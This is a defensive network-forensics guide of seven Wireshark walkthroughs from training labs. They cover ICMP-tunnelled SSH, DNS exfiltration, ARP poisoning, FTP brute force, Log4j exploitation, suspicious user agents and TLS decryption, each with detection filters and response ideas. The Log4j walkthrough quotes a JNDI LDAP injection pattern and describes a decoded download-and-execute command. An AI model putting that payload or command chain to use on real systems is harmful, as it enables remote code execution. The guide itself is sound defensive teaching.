# 5. Investigation walkthroughs

Each walkthrough follows the same method:

**Know normal → spot the anomaly → narrow down → look inside → form a hypothesis → prove it → act.**

Values are generalised; these are written from training labs to show the reasoning, not to give answers.

---

## Walkthrough 1: What's hiding inside these pings?

**Starting point:** a capture with a lot of ICMP traffic between two internal hosts.

1. **Know normal.** A normal ping is small, counts up its sequence numbers, gets a reply of the same size and carries boring data (the alphabet on Windows, counting bytes on Linux).
2. **Spot the anomalies.** Packets were larger than normal, every packet had the same sequence number (`seq=0/0`), and many showed "no response found".
3. **Narrow down.** `data.len > 64 and icmp` isolated the oversized pings.
4. **Sort by Length.** Some packets were around **ten times** the normal size. Something was being carried inside.
5. **Look inside.** The data in the large packets looked random. Random-looking data usually means **encryption**.
6. **Hypothesis.** Encrypted protocols start with a **plain-text greeting** before encryption begins. Remote-access protocols announce their name and version.
7. **Prove it.** Searching packet bytes (`Ctrl + F` → Packet bytes → String) found a banner like `SSH-2.0-OpenSSH_x.x` in **both directions**, the two halves of an SSH handshake.

**Conclusion:** an SSH session was tunnelled inside ICMP to bypass firewalls that allow ping.

**Response ideas:** block or rate-limit ICMP at the perimeter, alert on oversized ICMP, investigate both hosts for compromise.

---

## Walkthrough 2: Data leaving through DNS

1. **Know normal.** DNS queries are short, readable names (`www.example.com`).
2. **Narrow down.** `dns.qry.name.len > 15 and !mdns` still showed normal vendor lookups, so the threshold was raised: `dns.qry.name.len > 50 and !mdns`.
3. **Spot the pattern.** Every remaining query had a long **hex-encoded** subdomain and used unusual record types (MX, TXT, CNAME), all ending in the **same domain**.
4. **Confirm.** Checked several packets from different points in the list (and Statistics > DNS) to make sure every suspicious query went to the same domain.

**Conclusion:** data was being chopped into chunks, encoded and sent as DNS lookups to an attacker-controlled domain (exfiltration or C2, typical of tools like dnscat).

**Response ideas:** block the domain, find which host sent the queries, alert on long DNS names and high query volumes to one domain.

---

## Walkthrough 3: ARP poisoning and stolen credentials

1. **Find the conflict.** `arp.duplicate-address-detected` showed two MAC addresses claiming the gateway's IP.
2. **Identify the attacker.** One MAC claimed its own IP **and** the gateway's IP, and was telling the gateway it was the victim, poisoning **both directions**.
3. **Measure the activity.** `arp.opcode == 1 and eth.src == <attacker MAC>` showed many ARP requests (network scanning before the attack).
4. **Confirm the MITM.** `http and eth.dst == <attacker MAC>`: the victim's web traffic looked normal at the IP level but was delivered to the attacker's network card.
5. **Find the impact.** `urlencoded-form` revealed login forms sent over plain HTTP. Usernames and passwords were readable.

**Lesson:** MAC addresses reveal what IP addresses hide. And plain HTTP logins are readable by anyone in the middle.

**Response ideas:** isolate the attacker's device, enable Dynamic ARP Inspection on switches, reset exposed passwords, enforce HTTPS.

---

## Walkthrough 4: Reconstructing an FTP session

1. **Count failures.** `ftp.response.code == 530` showed hundreds of failed logins: brute force.
2. **Read the session.** Follow > TCP Stream on the suspicious connection showed, in order:
   - anonymous login (`USER ftp`)
   - file listing, then `SIZE` and `RETR` of a document (downloaded)
   - `STOR` of another file (uploaded)
   - creating and removing test directories (checking permissions)
   - `SITE CHMOD 777` on a file, which the server **denied**

**Lesson:** response code 213 can mean a file **size** (plain number) or a **modification time** (14 digits, `YYYYMMDDhhmmss`). Read the value, not just the code.

**Response ideas:** disable anonymous FTP, replace FTP with SFTP, review uploaded files.

---

## Walkthrough 5: A Log4j exploitation attempt

1. **Research first.** Log4j attacks start with a POST and contain `jndi`.
2. **Filter.** `http.request.method == "POST" and frame contains "jndi"` found one request.
3. **Look inside.** The User-Agent held `${jndi:ldap://<attacker>:1389/Basic/Command/Base64/<payload>}`.
4. **Decode safely.** `echo '<payload>' | base64 -d` printed a command that **downloads a script from a second server, makes it executable and runs it** (`wget …; chmod +x …; ./…`).

**Indicators:** the attacker's IP, the LDAP server, the download server and the script name.

**Response ideas:** patch Log4j, block the indicators, check the target server for the downloaded script and outbound connections.

---

## Walkthrough 6: Who is the attacker? User agents

1. **Show user agents as a column** (right-click the User-Agent field > Apply as Column) and sort.
2. **Filter for known tools:** Nmap, Nikto, Wfuzz and sqlmap appeared.
3. **Filter for imitations:** `http.user_agent and !(http.user_agent contains "Mozilla")` surfaced a payload (`${jndi…}`) and a **misspelt browser name** ("Mozlila"), next to otherwise identical genuine requests.
4. **Rule out noise:** `Microsoft-WNS` and an SSDP device user agent looked unusual but were legitimate services.

**Lesson:** filters find what you expect; reading finds what you don't. Use both.

---

## Walkthrough 7: Decrypting HTTPS

1. **Before decryption:** only TLS was visible. The **Client Hello** still showed **which site** was visited (SNI).
2. **Load the key log file:** Edit > Preferences > Protocols > TLS > (Pre)-Master-Secret log filename.
3. **After decryption:** traffic appeared as HTTP/2 with readable headers (`:authority`, `:path`), and **File > Export Objects > HTTP** recovered files sent over HTTPS.

**Lesson:** without the keys captured **at the time**, HTTPS content can't be read later. Metadata (IPs, SNI, timing) is still valuable.
